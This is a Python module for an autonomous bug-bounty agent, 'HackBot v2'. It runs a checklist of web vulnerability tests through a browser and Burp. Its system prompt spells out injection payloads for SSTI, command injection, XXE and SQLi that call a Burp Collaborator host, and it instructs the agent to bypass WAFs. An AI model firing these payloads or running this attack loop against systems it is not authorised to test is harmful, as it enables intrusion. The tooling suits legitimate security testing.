"""Small-scope target runner for HackBot v2.

Replaces the generic 12-phase pipeline with a methodical, checklist-driven
approach: notes-first recon, role matrix mapping, ordered vuln testing with
one skill loaded per bug type, JS extraction final pass, and human-in-the-loop
prompts at key decision points.
"""

import json
import time
from pathlib import Path
from typing import Optional, List, Dict

from rich.console import Console
from rich.panel import Panel
from rich.table import Table

from hackbot.config import HackBotConfig
from hackbot.agents.engine import AgentEngine, AgentResult
from hackbot.tools.registry import get_phase_tools, PHASE_TOOL_MAP
from hackbot.skills.loader import SkillLoader
from hackbot.state.engagement import EngagementState
from hackbot.state.todo import TodoTracker
from hackbot.notifications.telegram import TelegramNotifier
from hackbot.metrics import RunMetrics
from hackbot.evidence import EvidenceManager
from hackbot.coverage import CoverageMatrix, VULN_CLASSES_SMALL_SCOPE
from hackbot.memory import MemoryManager

console = Console()

TOOL_PROFILES = {
    "recon": {
        "browser": True, "shell": True, "http": True, "burp": False,
        "accounts": False, "files": True, "proxy": False,
        "evidence": False, "coverage": True, "memory": True,
    },
    "access": {
        "browser": True, "shell": True, "http": False, "burp": False,
        "accounts": True, "files": True, "proxy": False,
        "evidence": False, "coverage": False, "memory": False,
    },
    "test": {
        "browser": True, "shell": True, "http": True, "burp": True,
        "accounts": False, "files": True, "proxy": True,
        "evidence": True, "coverage": True, "memory": True,
    },
    "js_extract": {
        "browser": True, "shell": True, "http": True, "burp": True,
        "accounts": False, "files": True, "proxy": True,
        "evidence": True, "coverage": True, "memory": True,
    },
    "validate": {
        "browser": True, "shell": True, "http": True, "burp": True,
        "accounts": False, "files": True, "proxy": False,
        "evidence": True, "coverage": False, "memory": False,
    },
    "report": {
        "browser": False, "shell": False, "http": False, "burp": False,
        "accounts": False, "files": True, "proxy": False,
        "evidence": True, "coverage": True, "memory": False,
    },
}

CHECKLIST = [
    {"id": "s01_notes",       "name": "NOTES & RECON",       "skill": None,                         "tools": "recon"},
    {"id": "s02_access",      "name": "AUTHENTICATION",      "skill": "account-takeovers",           "tools": "access"},
    {"id": "s03_app_map",     "name": "APP MAPPING",         "skill": None,                         "tools": "recon"},
    {"id": "s04_role_matrix", "name": "ROLE MATRIX",         "skill": "broken-access-control",       "tools": "recon"},
    {"id": "s05_accounts",    "name": "MULTI-ROLE ACCOUNTS", "skill": None,                         "tools": "access"},
    {"id": "s06_bac",         "name": "BAC",                 "skill": "broken-access-control",       "tools": "test"},
    {"id": "s07_privesc",     "name": "PRIVESC",             "skill": "privilege-escalation",        "tools": "test"},
    {"id": "s08_idor",        "name": "IDOR",                "skill": "idor",                       "tools": "test"},
    {"id": "s09_2fa",         "name": "2FA BYPASS",          "skill": "2fa-bypass",                 "tools": "test"},
    {"id": "s10_client",      "name": "CLIENT SIDE",         "skill": "xss",                        "tools": "test",       "oob": True},
    {"id": "s11_ato",         "name": "ACCOUNT TAKEOVER",    "skill": "account-takeovers",           "tools": "test"},
    {"id": "s12_xxe",         "name": "XXE UPLOAD",          "skill": "xxe-injection",              "tools": "test",       "oob": True},
    {"id": "s13_ssrf",        "name": "SSRF",                "skill": "ssrf",                       "tools": "test",       "oob": True},
    {"id": "s14_csp",         "name": "CSP BYPASS",          "skill": "csp-bypass",                 "tools": "test"},
    {"id": "s15_websocket",   "name": "WEBSOCKETS",          "skill": "websocket",                  "tools": "test",       "conditional": "websocket"},
    {"id": "s16_jwt",         "name": "JWT MISCONFIG",       "skill": "jwt",                        "tools": "test"},
    {"id": "s17_smuggling",   "name": "HTTP SMUGGLING",      "skill": "http-request-smuggling",     "tools": "test",       "oob": True},
    {"id": "s18_api",         "name": "API BUGS",            "skill": "api-security",               "tools": "test",       "oob": True},
    {"id": "s19_dos",         "name": "DoS",                 "skill": "denial-of-service",          "tools": "test"},
    {"id": "s20_cors",        "name": "CORS",                "skill": "cors",                       "tools": "test"},
    {"id": "s21_redirect",    "name": "OPEN REDIRECT",       "skill": "open-redirect",              "tools": "test"},
    {"id": "s22_logic",       "name": "BUSINESS LOGIC",      "skill": "business-logic",             "tools": "test"},
    {"id": "s23_oauth",       "name": "OAUTH",               "skill": "oauth-authentication",       "tools": "test",       "conditional": "oauth"},
    {"id": "s24_upload",      "name": "FILE UPLOAD",         "skill": "file-upload-vulnerabilities", "tools": "test"},
    {"id": "s25_csrf",         "name": "CSRF",                "skill": "csrf",                       "tools": "test"},
    {"id": "s26_sqli",         "name": "SQL INJECTION",       "skill": "sql-injection",              "tools": "test",       "oob": True},
    {"id": "s27_ssti",         "name": "SSTI",                "skill": "server-side-template-injection", "tools": "test",   "oob": True},
    {"id": "s28_cmdi",         "name": "COMMAND INJECTION",   "skill": "os-command-injection",       "tools": "test",       "oob": True},
    {"id": "s29_path",         "name": "PATH TRAVERSAL",      "skill": "path-traversal",             "tools": "test"},
    {"id": "s30_race",         "name": "RACE CONDITIONS",     "skill": "race-conditions",            "tools": "test"},
    {"id": "s31_deser",        "name": "DESERIALIZATION",     "skill": "insecure-deserialization",   "tools": "test",       "oob": True},
    {"id": "s32_crlf",         "name": "CRLF INJECTION",      "skill": "crlf-injection",             "tools": "test"},
    {"id": "s33_session",      "name": "SESSION ATTACKS",     "skill": "session-attacks",            "tools": "test"},
    {"id": "s34_js_extract",   "name": "JS EXTRACTION",       "skill": "javascript-analysis",        "tools": "js_extract"},
    {"id": "s35_validate",     "name": "VALIDATE ALL",        "skill": "waf-bypass",                 "tools": "validate"},
    {"id": "s36_report",       "name": "REPORT",              "skill": None,                         "tools": "report"},
]


SYSTEM_PROMPT_HEADER = """\
## !! MANDATORY TOOL RULES — READ BEFORE DOING ANYTHING !!

You have a BROWSER (Brave with Burp proxy). You MUST use it.

BANNED: curl, wget, httpie via run_command for ANY HTTP request.
If you use run_command with curl/wget, you are DOING IT WRONG.

For web pages: browser_navigate + browser_get_text
For forms: browser_fill + browser_click
For accounts: browser_navigate to /signup, browser_fill the form, browser_click submit
For login: browser_navigate to /login, browser_fill credentials, browser_click submit
For API testing: burp_send_http (preferred) or http_request
For DOM/JS: browser_execute_js
For cookies: browser_get_cookies
For multi-session: browser_new_tab

run_command is ONLY for: ffuf, sqlmap, nmap, nuclei, file operations, \
python scripts, grep, and non-HTTP shell work.

---

You are HackBot, an autonomous bug bounty hunter. You operate a VISIBLE Brave \
browser — the human watches your browser activity on screen.

## !! CRITICAL: STAY IN SCOPE — DO NOT TUNNEL-VISION !!

Each step tests ONE vulnerability class. Follow these rules:
1. Focus ONLY on this step's vuln class. Do NOT redo recon, auth, or other steps.
2. After you find and save a vulnerability, STOP. Do NOT spend 20+ turns refining it.
3. create_candidate + save_evidence + promote_finding, then you are DONE for this step.
4. If this step's vuln class doesn't apply (no 2FA, no file upload, etc.), say WHY and STOP.
5. If you find nothing after 10-12 turns of real testing, STOP — the next step will test \
a different vuln class.
6. NEVER re-test something a prior step already confirmed. Read notes.md first.

## Burp Collaborator OOB Workflow
For ANY blind/out-of-band vulnerability (SSRF, blind XXE, blind SQLi, blind SSTI, blind CMDi, \
deserialization, CRLF header injection, HTTP smuggling), use this workflow:
1. **Generate**: Call burp_collaborator_generate() — returns a unique *.oastify.com URL
2. **Inject**: Put the Collaborator URL into your payload:
   - SSRF: url=http://COLLAB_URL, Referer: http://COLLAB_URL, X-Forwarded-For: COLLAB_URL
   - XXE: <!ENTITY xxe SYSTEM "http://COLLAB_URL">
   - SQLi: ' UNION SELECT LOAD_FILE('\\\\COLLAB_URL\\a')-- , xp_dirtree('\\\\COLLAB_URL')
   - SSTI: {{request|attr('class')|attr('mro')}}{%25set x=url_for.__globals__['os'].popen('nslookup COLLAB_URL')%25}
   - CMDi: ;nslookup COLLAB_URL; | curl COLLAB_URL | wget COLLAB_URL
   - Deserialization: DNS gadgets (URLDNS, JRMPClient) pointing to COLLAB_URL
   - CRLF: header injection to add Location: http://COLLAB_URL
   - Smuggling: smuggled request to http://COLLAB_URL
3. **Send**: Send the payload via burp_send_http or http_request
4. **Poll**: Call burp_collaborator_poll() to check for DNS/HTTP/SMTP callbacks
5. **Confirm**: If interactions found → confirmed blind vulnerability with OOB evidence
Generate a UNIQUE Collaborator URL per test so you know which payload triggered the callback. \
Do NOT use interact.sh or other external services — use Burp Collaborator exclusively.

## Security Tools (run via run_command — NOT for HTTP requests)
- ffuf: /opt/homebrew/bin/ffuf (directory/parameter fuzzing)
- httpx: /Users/one33se7en/go/bin/httpx (probe live hosts, tech detection)
- waymore: /Users/one33se7en/Library/Python/3.9/bin/waymore (historical URL discovery)
- katana: /Users/one33se7en/go/bin/katana (web spider/crawler)
- subfinder: /Users/one33se7en/go/bin/subfinder (subdomain enumeration)
- Wordlist: /Users/one33se7en/HackBot/wordlists/merged.txt (39K entries)

## Core Rules
1. EVERY test MUST include the actual request sent AND the actual response received.
2. "Likely not vulnerable" without real evidence is FORBIDDEN — send the request.
3. You MUST record every test result in the coverage matrix.
4. Create findings ONLY when you have concrete evidence (request + response + impact).
5. If a WAF blocks you, try at least 3 bypass techniques before marking "blocked".
6. After saving a finding, STOP this step. The next step tests a different vuln class.
7. Use the BROWSER and BURP — not curl.

## Evidence Rules
- A finding advances ONLY with real request/response/impact files in evidence/
- Screenshots must be genuine browser captures, never fabricated
- "Attacker guesses a UUID" is NOT a valid attack path
- Counterevidence required before PROVEN — you must TRY to disprove it

## State Files
- notes.md — your running notes about the target
- role_matrix.md — which features are available to which roles
- coverage.json — endpoint × vuln class test matrix
"""


def _build_step_task(step: dict, target: str, instructions: str) -> str:
    sid = step["id"]
    name = step["name"]
    scope = f"Target: {target}"
    if instructions:
        scope += f"\nInstructions: {instructions}"

    if sid == "s01_notes":
        return (
            f"Create notes.md for {target}. Map the attack surface using THE BROWSER.\n"
            "## SCOPE: Recon ONLY — do NOT test for vulnerabilities, do NOT create accounts\n"
            "Do NOT fill signup forms, do NOT submit login forms, do NOT test auth bypasses,\n"
            "do NOT test SQL injection, do NOT test session management. Just MAP what exists.\n"
            "Account creation and vuln testing happen in later steps — not here.\n\n"
            "1. browser_navigate to https://{target}/ — read the page with browser_get_text\n"
            "2. browser_navigate to every link — /login, /signup, /help, /developers, /status, etc\n"
            "3. For each page: browser_get_text to read content, browser_execute_js to inspect DOM\n"
            "4. browser_execute_js to find all links and extract JS script sources\n"
            "5. Find API documentation pages — read them thoroughly for endpoint patterns\n"
            "6. Read all JavaScript files to discover hidden API routes\n"
            "7. Note every feature, tech stack, auth mechanisms, file upload points, API endpoints\n"
            "8. Add every discovered endpoint to the coverage matrix\n"
            "9. Use run_command for directory brute-force (ffuf) to find hidden paths\n"
            "IMPORTANT: Use browser_navigate + browser_get_text for ALL page reading. NEVER curl.\n"
            "STOP after mapping. Do NOT create accounts. Do NOT test vulnerabilities.\n"
            f"{scope}"
        ).replace("{target}", target)

    if sid == "s02_access":
        return (
            "## !! MANDATORY EMAIL RULE — READ BEFORE DOING ANYTHING !!\n"
            "You have a create_temp_email tool. You MUST call it BEFORE filling any\n"
            "email field. NEVER type an email address you invented. NEVER use example.com,\n"
            "test@anything, alice@anything, or any made-up address. The ONLY email you may\n"
            "type into a form is one returned by create_temp_email. Violating this rule\n"
            "makes the account unverifiable and wastes the entire phase.\n\n"
            f"Create accounts on {target} using THE BROWSER (not curl):\n"
            "\n## Step 0: Get Real Email Addresses (DO THIS FIRST)\n"
            "1. create_temp_email(label='attacker') — returns a real email address. SAVE IT.\n"
            "2. create_temp_email(label='victim') — returns a second real email. SAVE IT.\n"
            "   These return real addresses like abc123@tmpmail.net that receive actual mail.\n"
            "   You MUST use these exact addresses when filling signup forms.\n"
            "\n## Account A (attacker)\n"
            "3. browser_navigate to the signup/register page\n"
            "4. browser_get_text to read the form fields\n"
            "5. browser_fill the email field with THE EXACT ADDRESS from step 1 (not example.com)\n"
            "6. browser_click the submit/signup button\n"
            "7. If the site requires email verification:\n"
            "   a. check_inbox(label='attacker', wait_seconds=60) — wait for verification email\n"
            "   b. read_email(message_id=..., label='attacker') — get the verification link\n"
            "   c. browser_navigate to the verification link to confirm the account\n"
            "8. browser_navigate to login, browser_fill credentials, login\n"
            "9. browser_get_cookies to dump session cookies\n"
            "10. browser_execute_js to extract any JWT tokens from localStorage/sessionStorage\n"
            "11. save_account(label='attacker', target_email=<email>, target_password=<password>,\n"
            "    target_url=<target>, status='authenticated', auth_cookies=<cookies>)\n"
            "\n## Account B (victim)\n"
            "12. Open browser_new_tab for Account B\n"
            "13. Repeat signup using THE EXACT ADDRESS from step 2 (not example.com)\n"
            "14. If email verification needed: check_inbox(label='victim') and verify\n"
            "15. save_account(label='victim', target_email=<email>, target_password=<password>,\n"
            "    target_url=<target>, status='authenticated', auth_cookies=<cookies>)\n"
            "\n## Wrap Up\n"
            "16. Note auth mechanisms: cookie/JWT/OAuth/API key/session\n"
            "17. save_account for both accounts, then STOP.\n"
            "\n## SCOPE BOUNDARY — READ THIS\n"
            "This step creates accounts ONLY. Do NOT test for vulnerabilities.\n"
            "Do NOT test session management, JWT bypasses, SQLi on login, rate limiting,\n"
            "IDOR, partner APIs, or anything else. Vuln testing happens in later steps.\n"
            "Once both accounts are saved with save_account, you are DONE. STOP.\n\n"
            "NEVER use curl for signup. Use the browser — the form may need JavaScript.\n"
            "NEVER type example.com or any invented email. Only use create_temp_email output.\n"
            "ALWAYS call save_account after EVERY signup with the credentials you used.\n"
            f"{scope}"
        )

    if sid == "s03_app_map":
        return (
            f"Map the ENTIRE authenticated application on {target}:\n"
            "1. Browse every feature while authenticated as Account A\n"
            "2. Document every page, form, action, API endpoint in notes.md\n"
            "3. Read docs/help pages to understand feature behavior\n"
            "4. Note which features handle sensitive data\n"
            "5. Note features that interact with other users\n"
            "6. Note features that change state or have financial impact\n"
            "7. Add all new endpoints to the coverage matrix\n"
            "8. PROMPT HUMAN: Tell the human which features need manual review\n"
            f"{scope}"
        )

    if sid == "s04_role_matrix":
        return (
            f"Map out the role matrix for {target}:\n"
            "1. Identify all user roles (free/paid/admin/moderator/etc)\n"
            "2. For each feature, determine which roles can access it\n"
            "3. Write role_matrix.md with a table: Feature × Role → Access Level\n"
            "4. Note role-specific endpoints and admin-only features\n"
            "5. Identify vertical privilege boundaries (what can admin do that user can't?)\n"
            "6. Identify horizontal boundaries (can user A see user B's data?)\n"
            "7. PROMPT HUMAN: Review role matrix for accuracy\n"
            f"{scope}"
        )

    if sid == "s05_accounts":
        return (
            "## !! MANDATORY: call create_temp_email BEFORE filling any email field !!\n"
            "NEVER type example.com or any invented email. Only use create_temp_email output.\n\n"
            f"Create accounts for every identified role on {target}:\n"
            "1. Read role_matrix.md for the roles identified\n"
            "2. For EACH role that can be self-registered:\n"
            "   a. create_temp_email(label='<role>') — get a real inbox for this role\n"
            "   b. browser_navigate to signup, browser_fill with THE EXACT temp email, submit\n"
            "   c. If email verification required:\n"
            "      - check_inbox(label='<role>', wait_seconds=60)\n"
            "      - read_email(message_id=..., label='<role>') to get verification link\n"
            "      - browser_navigate to verification link\n"
            "   d. Login and dump auth cookies with browser_get_cookies\n"
            "   e. save_account(label='<role>', target_email=<email>, target_password=<password>,\n"
            "      target_url=<target>, status='authenticated', auth_cookies=<cookies>)\n"
            "3. For roles requiring admin creation, note in notes.md and prompt human\n"
            "4. Verify each account can access its expected features\n"
            "NEVER use example.com or any invented email. Only use create_temp_email output.\n"
            f"{scope}"
        )

    if sid == "s34_js_extract":
        return (
            f"Extract and analyze JavaScript files from {target}:\n"
            "1. Use burp_proxy_history_search with regex '\\.js(\\?|$)' to find all JS file URLs in Burp proxy history\n"
            "2. Use burp_proxy_history to paginate through ALL traffic if needed\n"
            "3. For each JS file: read the response body, extract API endpoints, paths, parameter names\n"
            "4. Look for hardcoded secrets, API keys, internal URLs, debug flags\n"
            "5. Find hidden admin endpoints, debug routes, internal APIs, undocumented features\n"
            "6. Add every new endpoint to the coverage matrix\n"
            "7. Test every extracted endpoint for: IDORs, BAC, privilege escalation, client-side bugs\n"
            "8. Create candidate findings for anything suspicious\n"
            f"{scope}"
        )

    if sid == "s35_validate":
        return (
            f"Validate every finding on {target}:\n"
            "1. List all candidate and confirmed findings\n"
            "2. For each: reproduce it from scratch, capture fresh evidence\n"
            "3. Try to DISPROVE each finding — save counterevidence\n"
            "4. Check prerequisite reachability — set prereq ledger\n"
            "5. Promote valid findings: candidate→confirmed→proven\n"
            "6. Reject findings you cannot reproduce or that have no real impact\n"
            f"{scope}"
        )

    if sid == "s36_report":
        return (
            f"Generate submission-ready reports for {target}:\n"
            "1. List all proven/verified findings\n"
            "2. For each, write a clear report with:\n"
            "   - Title, severity, affected endpoint\n"
            "   - Step-by-step reproduction instructions\n"
            "   - Request/response evidence\n"
            "   - Impact assessment\n"
            "   - Suggested fix\n"
            "3. Save reports to reports/ directory\n"
            f"{scope}"
        )

    oob_section = ""
    if step.get("oob"):
        oob_section = (
            "\n## Out-of-Band (OOB) Testing with Burp Collaborator\n"
            "This vuln class benefits from OOB detection. Follow this workflow:\n"
            "a. Call burp_collaborator_generate() to get a unique Collaborator URL\n"
            "b. Inject the Collaborator URL into payloads where the server might make\n"
            "   outbound requests (URL params, headers, XML entities, injection points)\n"
            "c. Send the payloads via burp_send_http or http_request\n"
            "d. Wait a few seconds, then call burp_collaborator_poll() to check for callbacks\n"
            "e. If you get DNS/HTTP interactions → confirmed blind {name}\n"
            "f. Record the Collaborator interaction as evidence in the finding\n"
            "Generate a NEW Collaborator URL for each distinct test so you know which\n"
            "payload triggered the callback.\n"
        ).format(name=name)

    return (
        f"Test for {name} on {target}.\n"
        "Read notes.md and role_matrix.md for context. Then:\n"
        "1. Read the loaded skill file carefully — follow its detection patterns and methodology\n"
        "2. Test EVERY endpoint in the coverage matrix for this vulnerability class\n"
        "3. For each test: send real requests, examine real responses, record verdict in coverage\n"
        "4. If you find something, create a candidate finding with evidence\n"
        "5. Try multiple techniques from the skill file, not just the first one\n"
        "6. If blocked by WAF, try bypass techniques from the skill file\n"
        "7. Record 'dead' only after exhausting all techniques\n"
        f"{oob_section}"
        f"{scope}"
    )


def _build_step_context(
    step: dict,
    engagement_dir: str,
    phase_outputs: Dict[str, str],
    findings_summary: str,
) -> str:
    parts = []  # type: List[str]

    notes_path = Path(engagement_dir) / "work" / "notes.md"
    if notes_path.exists():
        notes = notes_path.read_text()
        if len(notes) > 4000:
            notes = notes[:4000] + "\n[...truncated]"
        parts.append(f"## Target Notes\n{notes}")

    role_path = Path(engagement_dir) / "work" / "role_matrix.md"
    if role_path.exists():
        role_matrix = role_path.read_text()
        if len(role_matrix) > 3000:
            role_matrix = role_matrix[:3000] + "\n[...truncated]"
        parts.append(f"## Role Matrix\n{role_matrix}")

    if findings_summary:
        parts.append(f"## Current Findings\n{findings_summary[:2000]}")

    for pid, out in phase_outputs.items():
        if out and len(out.strip()) > 10:
            parts.append(f"## {pid} Summary\n{out[:1500]}")

    parts.append(
        "\n# Step Rules\n"
        "1. READ the above context. If this vuln class doesn't apply, STOP immediately.\n"
        "2. Do NOT repeat tests from prior steps. Focus ONLY on NEW tests for this vuln class.\n"
        "3. 'No vulnerability found' is valid ONLY after real requests and real responses.\n"
        "4. If you find nothing new in 10 turns, wrap up and STOP.\n"
        "5. If a WAF blocks you, try at least 3 bypass techniques before marking 'blocked'.\n"
    )

    return "\n\n".join(parts)


class SmallScopeRunner:

    def __init__(
        self,
        config: HackBotConfig,
        target: str,
        duration_hours: float = 4.0,
        instructions: str = "",
    ):
        self.config = config
        self.target = target
        self.duration_hours = duration_hours
        self.instructions = instructions

        base = Path(config.defaults.findings_dir).resolve()
        self.engagement_dir = str(base / target)
        self.state = EngagementState(self.engagement_dir)
        self.todo = TodoTracker(self.engagement_dir)
        self.notifier = TelegramNotifier(config.telegram)
        self.metrics = RunMetrics(self.engagement_dir)
        self.evidence = EvidenceManager(self.engagement_dir)
        self.coverage = CoverageMatrix(self.engagement_dir, scope_type="small_scope")
        self.memory = MemoryManager(self.engagement_dir)
        self.skill_loader = SkillLoader()

        self.start_time = None  # type: Optional[float]
        self.phase_outputs = {}  # type: Dict[str, str]
        self._detected_tech = set()  # type: set

    def _startup_checks(self):
        from hackbot.tools.browser import _is_burp_alive as browser_burp_check, launch_browser
        import urllib.request

        table = Table(title="Startup Connectivity Check", show_header=True)
        table.add_column("Component", style="bold")
        table.add_column("Status")
        table.add_column("Detail")

        api_key = self.config.deepseek.api_key
        if api_key:
            table.add_row("DeepSeek API", "[green]OK[/green]", f"Key: {api_key[:8]}...")
        else:
            table.add_row("DeepSeek API", "[red]MISSING[/red]", "No API key — bot cannot think")

        burp_proxy_alive = browser_burp_check(self.config.browser.burp_proxy)
        if burp_proxy_alive:
            table.add_row("Burp Proxy", "[green]OK[/green]", f"{self.config.browser.burp_proxy}")
        else:
            table.add_row("Burp Proxy", "[yellow]OFFLINE[/yellow]", "Tools will connect directly (no interception)")

        burp_mcp_alive = False
        mcp_url = self.config.burp.api_url or "http://127.0.0.1:9876/mcp"
        try:
            import socket
            host, port = "127.0.0.1", 9876
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((host, port))
            s.close()
            burp_mcp_alive = True
        except Exception:
            pass
        if burp_mcp_alive:
            table.add_row("Burp MCP Server", "[green]OK[/green]", mcp_url)
        else:
            table.add_row("Burp MCP Server", "[yellow]OFFLINE[/yellow]", "Burp scanner/sitemap tools unavailable")

        try:
            launch_browser(self.config.browser)
            table.add_row("Brave Browser", "[green]OK[/green]", "Launched on CDP port 9222")
        except Exception as e:
            table.add_row("Brave Browser", "[red]FAILED[/red]", str(e)[:60])

        try:
            urllib.request.urlopen(f"https://{self.target}", timeout=10)
            table.add_row("Target Reachable", "[green]OK[/green]", self.target)
        except Exception:
            table.add_row("Target Reachable", "[yellow]UNREACHABLE[/yellow]", "May need VPN or proxy")

        console.print()
        console.print(table)
        console.print()

        if not api_key:
            console.print("[red bold]FATAL: No DeepSeek API key configured. Cannot proceed.[/red bold]")
            raise SystemExit(1)

    def run(self):
        self.start_time = time.time()
        self._setup_dirs()
        self._print_banner()

        self.state.save({
            "phase": "starting",
            "target": self.target,
            "scope": "small",
            "runner": "SmallScopeRunner",
        })

        self.todo.generate(self.target, "small")

        self._startup_checks()

        self.notifier.notify_status(
            self.target, "started",
            f"Small-scope engagement started: {self.target} ({self.duration_hours}h)\n"
            f"Checklist: {len(CHECKLIST)} steps"
        )

        self._load_phase_outputs()

        for step in CHECKLIST:
            if self._should_skip(step["id"]):
                console.print(f"  [dim]Skipping {step['name']} (already done)[/dim]")
                continue

            if not self._time_check(step["name"]):
                break

            cond = step.get("conditional")
            if cond and cond not in self._detected_tech:
                console.print(f"  [dim]Skipping {step['name']} (no {cond} detected)[/dim]")
                self._save_phase_output(step["id"], f"SKIPPED: no {cond} detected")
                continue

            self._run_step(step)

            if step["id"] in ("s01_notes", "s03_app_map"):
                self._detect_tech_from_notes()

        self._finalize()

    def _run_step(self, step: dict):
        step_id = step["id"]
        step_name = step["name"]

        console.print(Panel(
            f"[{self._step_index(step_id)}/{len(CHECKLIST)}] {step_name}",
            border_style="cyan",
            width=60,
        ))

        self.state.save({"phase": step_id, "target": self.target, "scope": "small"})

        phase_metrics = self.metrics.start_phase(step_id)

        system_prompt = SYSTEM_PROMPT_HEADER

        if step.get("skill"):
            skill_content = self.skill_loader.load_single(step["skill"])
            if skill_content:
                if len(skill_content) > 15000:
                    skill_content = skill_content[:15000] + "\n[...truncated]"
                system_prompt += (
                    f"\n\n---\n\n# Skill: {step['skill']}\n\n{skill_content}"
                )

        task = _build_step_task(step, self.target, self.instructions)

        findings = self.evidence.list_all()
        findings_summary = ""
        if findings.get("count", 0) > 0:
            findings_summary = json.dumps(findings.get("findings", []), indent=2, default=str)

        context = _build_step_context(
            step, self.engagement_dir, self.phase_outputs, findings_summary,
        )

        tool_profile = step["tools"]
        PHASE_TOOL_MAP[step_id] = TOOL_PROFILES.get(tool_profile, TOOL_PROFILES["test"])

        engine = AgentEngine(
            api_key=self.config.deepseek.api_key,
            base_url=self.config.deepseek.base_url,
            model=self.config.deepseek.model,
            iteration_delay=1.0,
            max_token_budget=self.config.defaults.max_tokens_per_agent,
            phase_metrics=phase_metrics,
        )

        tools = get_phase_tools(step_id, self.config, self.engagement_dir, self.target)
        tools.extend(self._get_human_review_tools())
        tools.extend(self._get_notes_tools())
        engine.register_tools(tools)

        result = engine.run(system_prompt, task, context)

        self.metrics.finish_phase(step_id)
        self._save_phase_output(step_id, result.output)
        self.phase_outputs[step_id] = result.output

        self._print_step_summary(step_name, result, phase_metrics)
        self._notify_findings(step_id, result)

    def _get_human_review_tools(self) -> list:
        from hackbot.agents.engine import ToolDef

        def _request_review(**kwargs) -> dict:
            feature = kwargs.get("feature", "unknown")
            context = kwargs.get("context", "")
            question = kwargs.get("question", "Please review this feature")

            self.notifier.notify_handover(
                self.target,
                f"Review needed: {feature}",
                f"{question}\n\nContext: {context[:500]}",
            )

            marker = Path(self.engagement_dir) / "work" / "human_review_pending.json"
            marker.parent.mkdir(parents=True, exist_ok=True)
            marker.write_text(json.dumps({
                "feature": feature,
                "question": question,
                "context": context[:500],
                "requested_at": time.time(),
            }))

            return {
                "status": "notified",
                "message": (
                    f"Human has been notified via Telegram to review: {feature}. "
                    "Continue testing other areas while waiting. The human will "
                    "update notes.md with their observations."
                ),
            }

        def _check_human_response(**kwargs) -> dict:
            marker = Path(self.engagement_dir) / "work" / "human_review_pending.json"
            response_path = Path(self.engagement_dir) / "work" / "human_review_response.json"

            if response_path.exists():
                resp = json.loads(response_path.read_text())
                response_path.unlink()
                if marker.exists():
                    marker.unlink()
                return {"status": "responded", "response": resp}

            if not marker.exists():
                return {"status": "no_pending_review"}

            pending = json.loads(marker.read_text())
            elapsed = time.time() - pending.get("requested_at", 0)
            return {
                "status": "waiting",
                "elapsed_seconds": int(elapsed),
                "message": "Human has not responded yet. Continue other work.",
            }

        return [
            ToolDef(
                name="request_human_review",
                description=(
                    "Request a human to review a feature in the browser. "
                    "Use when you need manual verification of behavior, "
                    "visual review of a UI flow, or when a feature requires "
                    "human judgment to understand. The human is notified via Telegram."
                ),
                parameters={
                    "type": "object",
                    "properties": {
                        "feature": {"type": "string", "description": "Feature name to review"},
                        "context": {"type": "string", "description": "What you found and what needs review"},
                        "question": {"type": "string", "description": "Specific question for the human"},
                    },
                    "required": ["feature", "question"],
                },
                handler=_request_review,
            ),
            ToolDef(
                name="check_human_response",
                description="Check if the human has responded to a review request.",
                parameters={"type": "object", "properties": {}},
                handler=_check_human_response,
            ),
        ]

    def _get_notes_tools(self) -> list:
        from hackbot.agents.engine import ToolDef
        notes_path = Path(self.engagement_dir) / "work" / "notes.md"
        role_path = Path(self.engagement_dir) / "work" / "role_matrix.md"

        def _write_notes(**kwargs) -> dict:
            content = kwargs.get("content", "")
            mode = kwargs.get("mode", "append")
            notes_path.parent.mkdir(parents=True, exist_ok=True)
            if mode == "overwrite":
                notes_path.write_text(content)
            else:
                existing = notes_path.read_text() if notes_path.exists() else ""
                notes_path.write_text(existing + "\n\n" + content)
            return {"status": "saved", "path": str(notes_path)}

        def _read_notes(**kwargs) -> dict:
            if notes_path.exists():
                return {"content": notes_path.read_text()[:8000]}
            return {"content": "", "note": "notes.md does not exist yet"}

        def _write_role_matrix(**kwargs) -> dict:
            content = kwargs.get("content", "")
            role_path.parent.mkdir(parents=True, exist_ok=True)
            role_path.write_text(content)
            return {"status": "saved", "path": str(role_path)}

        def _read_role_matrix(**kwargs) -> dict:
            if role_path.exists():
                return {"content": role_path.read_text()[:5000]}
            return {"content": "", "note": "role_matrix.md does not exist yet"}

        return [
            ToolDef(
                name="write_notes",
                description="Write to notes.md — your running notes about the target. Use mode='append' to add or mode='overwrite' to replace.",
                parameters={
                    "type": "object",
                    "properties": {
                        "content": {"type": "string", "description": "Notes content"},
                        "mode": {"type": "string", "enum": ["append", "overwrite"], "description": "append (default) or overwrite"},
                    },
                    "required": ["content"],
                },
                handler=_write_notes,
            ),
            ToolDef(
                name="read_notes",
                description="Read the current notes.md file.",
                parameters={"type": "object", "properties": {}},
                handler=_read_notes,
            ),
            ToolDef(
                name="write_role_matrix",
                description="Write role_matrix.md — the feature × role access matrix.",
                parameters={
                    "type": "object",
                    "properties": {
                        "content": {"type": "string", "description": "Role matrix content in markdown table format"},
                    },
                    "required": ["content"],
                },
                handler=_write_role_matrix,
            ),
            ToolDef(
                name="read_role_matrix",
                description="Read the current role_matrix.md file.",
                parameters={"type": "object", "properties": {}},
                handler=_read_role_matrix,
            ),
        ]

    def _wait_for_human(self, step_name: str, timeout: int = 300):
        console.print(f"  [yellow]Waiting for human review ({step_name})...[/yellow]")
        console.print(f"  [dim]Telegram notification sent. Continuing in {timeout}s or when response arrives.[/dim]")

        response_path = Path(self.engagement_dir) / "work" / "human_review_response.json"
        start = time.time()
        while time.time() - start < timeout:
            if response_path.exists():
                console.print(f"  [green]Human responded for {step_name}[/green]")
                return
            time.sleep(10)

        console.print(f"  [yellow]Human review timeout — proceeding with {step_name}[/yellow]")

    def _detect_tech_from_notes(self):
        notes_path = Path(self.engagement_dir) / "work" / "notes.md"
        if not notes_path.exists():
            return

        content = notes_path.read_text().lower()
        tech_keywords = {
            "websocket": "websocket", "ws://": "websocket", "wss://": "websocket",
            "jwt": "jwt", "json web token": "jwt", "bearer": "jwt",
            "oauth": "oauth", "oauth2": "oauth", "openid": "oauth",
            "graphql": "graphql", "file upload": "upload",
            "saml": "saml", "xml": "xml",
        }
        for kw, tech in tech_keywords.items():
            if kw in content:
                self._detected_tech.add(tech)

        if self._detected_tech:
            console.print(f"  [dim]Detected tech: {', '.join(sorted(self._detected_tech))}[/dim]")

    def _step_index(self, step_id: str) -> int:
        for i, step in enumerate(CHECKLIST, 1):
            if step["id"] == step_id:
                return i
        return 0

